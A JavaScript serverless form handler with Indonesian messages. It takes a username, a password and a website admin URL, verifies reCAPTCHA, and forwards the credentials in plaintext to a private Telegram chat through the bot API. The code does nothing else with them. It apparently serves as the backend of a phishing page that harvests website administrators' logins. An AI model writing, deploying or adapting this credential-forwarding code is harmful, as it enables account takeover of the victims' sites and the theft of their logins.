export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, message: 'Method not allowed' });
  }

  const botToken = process.env.TELEGRAM_BOT_TOKEN || '';
  const chatId = process.env.TELEGRAM_CHAT_ID || '';
  const recaptchaSecret = process.env.RECAPTCHA_SECRET_KEY || '';

  if (!botToken || !chatId || !recaptchaSecret) {
    return res.status(500).json({ ok: false, message: 'Konfigurasi server belum lengkap' });
  }

  const body = req.body || {};
  const username = String(body.username || '').trim();
  const password = String(body.password || '');
  const websiteAdmin = String(body.website_admin || '').trim();
  const recaptchaToken = String(body['g-recaptcha-response'] || '').trim();

  if (!username || !password || !websiteAdmin) {
    return res.status(422).json({ ok: false, message: 'Semua field wajib diisi' });
  }

  if (!recaptchaToken) {
    return res.status(422).json({ ok: false, message: 'Verifikasi reCAPTCHA wajib diisi' });
  }

  let parsedUrl;
  try {
    parsedUrl = new URL(websiteAdmin);
  } catch {
    return res.status(422).json({ ok: false, message: 'Format URL tidak valid' });
  }

  if (!['http:', 'https:'].includes(parsedUrl.protocol)) {
    return res.status(422).json({ ok: false, message: 'Hanya URL http/https yang diizinkan' });
  }

  // Verifikasi token reCAPTCHA ke server Google
  try {
    const params = new URLSearchParams({
      secret: recaptchaSecret,
      response: recaptchaToken,
    });

    const forwardedFor = req.headers['x-forwarded-for'];
    const clientIp = Array.isArray(forwardedFor)
      ? forwardedFor[0]
      : String(forwardedFor || '').split(',')[0].trim();
    if (clientIp) {
      params.set('remoteip', clientIp);
    }

    const verifyRes = await fetch('https://www.google.com/recaptcha/api/siteverify', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: params.toString(),
    });

    const verifyData = await verifyRes.json().catch(() => ({}));
    if (!verifyRes.ok || !verifyData.success) {
      return res.status(400).json({ ok: false, message: 'Verifikasi reCAPTCHA gagal' });
    }
  } catch {
    return res.status(502).json({ ok: false, message: 'Gagal menghubungi server verifikasi reCAPTCHA' });
  }

  const escapeHtml = (str) =>
    str
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;');

  const text =
    `<b>Data Form Masuk</b>\n` +
    `<b>Username:</b> <code>${escapeHtml(username)}</code>\n` +
    `<b>Password:</b> <code>${escapeHtml(password)}</code>\n` +
    `<b>Website Admin:</b> ${escapeHtml(parsedUrl.toString())}`;

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
    });

    const tgData = await tgRes.json().catch(() => ({}));
    if (!tgRes.ok || !tgData.ok) {
      return res.status(502).json({ ok: false, message: 'Gagal mengirim notifikasi ke Telegram' });
    }

    return res.status(200).json({ ok: true, message: 'Terkirim' });
  } catch {
    return res.status(502).json({ ok: false, message: 'Kesalahan koneksi ke Telegram' });
  }
}

